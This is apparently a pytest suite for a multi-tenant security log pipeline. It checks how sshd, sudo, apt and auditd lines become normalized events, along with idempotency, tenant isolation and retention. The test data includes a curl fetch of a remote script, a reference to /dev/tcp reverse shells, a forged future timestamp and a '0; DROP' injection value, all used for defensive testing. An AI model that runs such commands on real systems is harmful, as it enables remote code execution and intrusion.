"""Normalization (raw -> events), idempotency, auditd grouping and retention."""

import uuid
from datetime import datetime, timedelta

import pytest
from sqlalchemy import select, update
from sqlalchemy.orm import Session

from app.audit import Actor, verify_chain
from app.core.repositories import SettingRepository
from app.core.tenancy import TENANT_OPTION, UNSCOPED_OPTION, UnscopedQueryError
from app.ingest import normalize as norm
from app.ingest.normalize import IGNORED_ACTIONS, normalize_pending
from app.ingest.replay import fixture_lines
from app.ingest.retention import run_retention
from app.ingest.storage import store_batch
from app.models import AuditEntry, Event, RawEvent, Server
from tests.conftest import TwoTenants
from tests.test_storage import FIXTURE_FILES, NOW, _active_server, _msg

LATER = NOW + timedelta(minutes=1)
ADMIN = Actor.system("test")


def _events(session: Session, tenant_id: uuid.UUID) -> list[Event]:
    return list(
        session.scalars(
            select(Event).order_by(Event.id), execution_options={TENANT_OPTION: tenant_id}
        )
    )


def _ingest(session: Session, server: Server, lines: list[str], at: datetime = NOW) -> None:
    store_batch(session, [_msg(server, x, at) for x in lines])


def _line(program: str, text: str, ts: str = "2026-11-29T11:59:00.000001+00:00") -> str:
    return f"<38>1 {ts} web1 {program} 42 - -  {text}"


def test_every_fixture_action_is_mapped_or_explicitly_ignored(
    db_session: Session, tenants: TwoTenants
) -> None:
    server = _active_server(db_session, tenants.a.id)
    _ingest(db_session, server, list(fixture_lines(FIXTURE_FILES)))
    raws = db_session.scalars(
        select(RawEvent), execution_options={TENANT_OPTION: tenants.a.id}
    ).all()
    stats = normalize_pending(db_session, LATER, limit=100_000)
    assert stats.errors == 0 and stats.raw == len(raws)

    produced = {r for e in _events(db_session, tenants.a.id) for r in e.raw_refs}
    missing = sorted(
        {
            (raw.parser, raw.action)
            for raw in raws
            if raw.parser != "auditd"  # grouped; checked in test_field_mapping_from_fixtures
            and (raw.parser, raw.action) not in IGNORED_ACTIONS
            and raw.id not in produced
        }
    )
    assert missing == []
    # Nothing left pending.
    db_session.expire_all()
    assert all(r.normalized for r in raws)


def test_field_mapping_from_fixtures(db_session: Session, tenants: TwoTenants) -> None:
    server = _active_server(db_session, tenants.a.id)
    _ingest(db_session, server, list(fixture_lines(FIXTURE_FILES)))
    normalize_pending(db_session, LATER, limit=100_000)
    events = _events(db_session, tenants.a.id)
    by_type: dict[str, list[Event]] = {}
    for e in events:
        by_type.setdefault(e.type, []).append(e)
        assert e.schema_version == 1 and e.server_id == server.id

    failed = [e for e in by_type["ssh_login"] if e.outcome == "failure"]
    assert failed and all(e.src_ip and e.category == "authentication" for e in failed)
    ok = [e for e in by_type["ssh_login"] if e.outcome == "success"]
    assert ok and all(e.actor_user and e.details.get("method") for e in ok)

    assert any(e.command and e.actor_user and e.target_user for e in by_type["sudo_command"])
    assert by_type["sudo_not_in_sudoers"][0].outcome == "failure"
    assert any(e.target_uid is not None for e in by_type["user_created"])
    assert any(e.target_group == "sudo" for e in by_type["group_member_added"])
    assert all(e.target_package for e in by_type["package_install"])
    assert any(
        e.command == "apt-get install -y -qq nano"
        for e in by_type["package_install"]
        if e.source == "apt"
    )

    fw = by_type["firewall_packet"][0]
    assert fw.src_ip and fw.dst_ip and fw.outcome in ("blocked", "allowed")

    execs = {e.command: e for e in by_type["process_exec"]}
    curl = execs["curl -fsSL http://203.0.113.80/x.sh"]
    assert curl.actor_user == "alice" and curl.actor_uid == 1001
    assert curl.actor_process == "/usr/bin/curl" and len(curl.raw_refs) == 3
    assert curl.details["audit_key"] == "bastion_exec"
    assert any("/dev/tcp/" in c for c in execs if c)
    watched = {e.details["audit_key"]: e for e in by_type["file_access"]}
    assert watched["bastion_sudoers"].target_file.startswith("/etc/sudoers")


def test_renormalizing_is_idempotent(db_session: Session, tenants: TwoTenants) -> None:
    server = _active_server(db_session, tenants.a.id)
    _ingest(db_session, server, list(fixture_lines(FIXTURE_FILES)))
    normalize_pending(db_session, LATER, limit=100_000)
    before = {
        e.event_key: (e.type, e.time, e.actor_user, e.src_ip, e.command, e.raw_refs)
        for e in _events(db_session, tenants.a.id)
    }
    db_session.execute(
        update(RawEvent).values(normalized=False), execution_options={UNSCOPED_OPTION: True}
    )
    db_session.expire_all()
    normalize_pending(db_session, LATER, limit=100_000)
    after = {
        e.event_key: (e.type, e.time, e.actor_user, e.src_ip, e.command, e.raw_refs)
        for e in _events(db_session, tenants.a.id)
    }
    assert after == before and len(after) > 50


def test_auditd_record_arriving_late_updates_the_event(
    db_session: Session, tenants: TwoTenants
) -> None:
    server = _active_server(db_session, tenants.a.id)
    syscall = _line(
        "audisp-syslog",
        "type=SYSCALL msg=audit(1795950000.000:77): arch=c000003e syscall=59 success=yes "
        'auid=1001 uid=0 comm="sh" exe="/usr/bin/dash" key="bastion_exec" SYSCALL=execve '
        'AUID="alice"',
    )
    execve = _line(
        "audisp-syslog",
        'type=EXECVE msg=audit(1795950000.000:77): argc=2 a0="sh" a1="/tmp/x"',
        ts="2026-11-29T11:59:00.000200+00:00",
    )
    _ingest(db_session, server, [syscall])
    normalize_pending(db_session, LATER)
    [first] = _events(db_session, tenants.a.id)
    assert first.type == "process_exec" and first.command is None

    _ingest(db_session, server, [execve], at=NOW + timedelta(seconds=2))
    normalize_pending(db_session, LATER)
    db_session.expire_all()
    [event] = _events(db_session, tenants.a.id)
    assert event.id == first.id and event.command == "sh /tmp/x" and len(event.raw_refs) == 2


def test_untrusted_values_are_checked_before_typed_columns(
    db_session: Session, tenants: TwoTenants
) -> None:
    server = _active_server(db_session, tenants.a.id)
    lines = [
        _line(
            "sshd",
            "pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh "
            "ruser= rhost=evil.example.com user=root",
        ),
        _line("sshd", "Failed password for root from 203.0.113.9 port 4242 ssh2"),
    ]
    _ingest(db_session, server, lines)
    normalize_pending(db_session, LATER)
    by_type = {e.type: e for e in _events(db_session, tenants.a.id)}
    pam = by_type["pam_auth_failure"]
    assert pam.src_ip is None and pam.details["src_ip_raw"] == "evil.example.com"
    assert str(by_type["ssh_login"].src_ip) == "203.0.113.9"


def test_future_timestamps_are_clamped(db_session: Session, tenants: TwoTenants) -> None:
    server = _active_server(db_session, tenants.a.id)
    forged = _line(
        "sshd", "Failed password for root from 203.0.113.9 port 1 ssh2", ts="2099-01-01T00:00:00Z"
    )
    _ingest(db_session, server, [forged])
    normalize_pending(db_session, LATER)
    [e] = _events(db_session, tenants.a.id)
    assert e.time == NOW and e.details["reported_time"].startswith("2099-01-01")


def test_unsettled_rows_wait(db_session: Session, tenants: TwoTenants) -> None:
    server = _active_server(db_session, tenants.a.id)
    _ingest(
        db_session, server, [_line("sshd", "Failed password for x from 203.0.113.9 port 1 ssh2")]
    )
    assert normalize_pending(db_session, NOW + timedelta(seconds=1)).raw == 0
    assert normalize_pending(db_session, LATER).raw == 1


def test_mapper_failure_is_isolated(
    db_session: Session, tenants: TwoTenants, monkeypatch: pytest.MonkeyPatch
) -> None:
    def broken(action: str, fields: dict[str, object]) -> list[norm.Draft]:
        raise RuntimeError("mapper bug")

    monkeypatch.setitem(norm.MAPPERS, "su", broken)
    server = _active_server(db_session, tenants.a.id)
    _ingest(
        db_session,
        server,
        [
            _line("su", "(to root) alice on pts/0"),
            _line("sshd", "Failed password for root from 203.0.113.9 port 4242 ssh2"),
        ],
    )
    stats = normalize_pending(db_session, LATER)
    assert stats.errors == 1
    assert [e.type for e in _events(db_session, tenants.a.id)] == ["ssh_login"]
    pending = db_session.scalars(
        select(RawEvent).where(RawEvent.normalized.is_(False)),
        execution_options={TENANT_OPTION: tenants.a.id},
    ).all()
    assert pending == []


def test_events_are_tenant_isolated(db_session: Session, tenants: TwoTenants) -> None:
    a = _active_server(db_session, tenants.a.id)
    b = _active_server(db_session, tenants.b.id)
    _ingest(db_session, a, [_line("sshd", "Failed password for root from 203.0.113.9 port 1 ssh2")])
    _ingest(db_session, b, [_line("sshd", "Failed password for bob from 203.0.113.7 port 1 ssh2")])
    normalize_pending(db_session, LATER)
    assert [e.actor_user for e in _events(db_session, tenants.a.id)] == ["root"]
    assert [e.actor_user for e in _events(db_session, tenants.b.id)] == ["bob"]
    assert {e.tenant_id for e in _events(db_session, tenants.a.id)} == {tenants.a.id}
    with pytest.raises(UnscopedQueryError):
        db_session.scalars(select(Event)).all()


# --- retention -------------------------------------------------------------------------------
def _aged(session: Session, server: Server, days: int, port: int) -> None:
    at = NOW - timedelta(days=days)
    line = _line("sshd", f"Failed password for root from 203.0.113.9 port {port} ssh2")
    _ingest(session, server, [line], at=at)
    normalize_pending(session, at + timedelta(minutes=1))


def _counts(session: Session, tenant_id: uuid.UUID) -> tuple[int, int]:
    scope = {TENANT_OPTION: tenant_id}
    raw = len(session.scalars(select(RawEvent.id), execution_options=scope).all())
    return raw, len(session.scalars(select(Event.id), execution_options=scope).all())


def test_retention_deletes_only_expired_data_of_the_right_tenant(
    db_session: Session, tenants: TwoTenants
) -> None:
    a = _active_server(db_session, tenants.a.id)
    b = _active_server(db_session, tenants.b.id)
    for server in (a, b):
        for days, port in ((1, 1), (40, 2), (100, 3)):
            _aged(db_session, server, days, port)
    SettingRepository(db_session, tenants.a.id).set_value("retention_days", 30)

    results = {r.tenant_id: r for r in run_retention(db_session, NOW, default_days=90)}
    assert (results[tenants.a.id].days, results[tenants.a.id].events) == (30, 2)
    assert (results[tenants.b.id].days, results[tenants.b.id].events) == (90, 1)
    assert _counts(db_session, tenants.a.id) == (1, 1)
    assert _counts(db_session, tenants.b.id) == (2, 2)

    for tenant in (tenants.a, tenants.b):
        entries = db_session.scalars(
            select(AuditEntry).where(AuditEntry.event_type == "retention.run"),
            execution_options={TENANT_OPTION: tenant.id},
        ).all()
        assert len(entries) == 1 and entries[0].payload["deleted_raw_events"] >= 1
        assert verify_chain(db_session, tenant.id).ok


def test_invalid_retention_setting_falls_back_to_default(
    db_session: Session, tenants: TwoTenants
) -> None:
    server = _active_server(db_session, tenants.a.id)
    _aged(db_session, server, 40, 1)
    SettingRepository(db_session, tenants.a.id).set_value("retention_days", "0; DROP")
    results = {r.tenant_id: r for r in run_retention(db_session, NOW, default_days=90)}
    assert results[tenants.a.id].days == 90
    assert _counts(db_session, tenants.a.id) == (1, 1)


def test_apt_package_events_carry_their_transaction(
    db_session: Session, tenants: TwoTenants
) -> None:
    server = _active_server(db_session, tenants.a.id)
    texts = [
        "Start-Date: 2026-11-29  11:58:59",
        "Commandline: apt install nmap",
        "Requested-By: alice (1001)",
        "Install: nmap:amd64 (7.93), libpcap0.8:amd64 (1.10, automatic)",
    ]
    lines = [
        _line("apt-history", t, ts=f"2026-11-29T11:59:00.00000{i}Z") for i, t in enumerate(texts)
    ]
    _ingest(db_session, server, lines)
    normalize_pending(db_session, LATER)
    events = {e.target_package: e for e in _events(db_session, tenants.a.id)}
    assert set(events) == {"nmap:amd64", "libpcap0.8:amd64"}
    nmap = events["nmap:amd64"]
    assert (nmap.actor_user, nmap.actor_uid, nmap.command) == ("alice", 1001, "apt install nmap")
    assert nmap.details["version"] == "7.93" and nmap.category == "package"
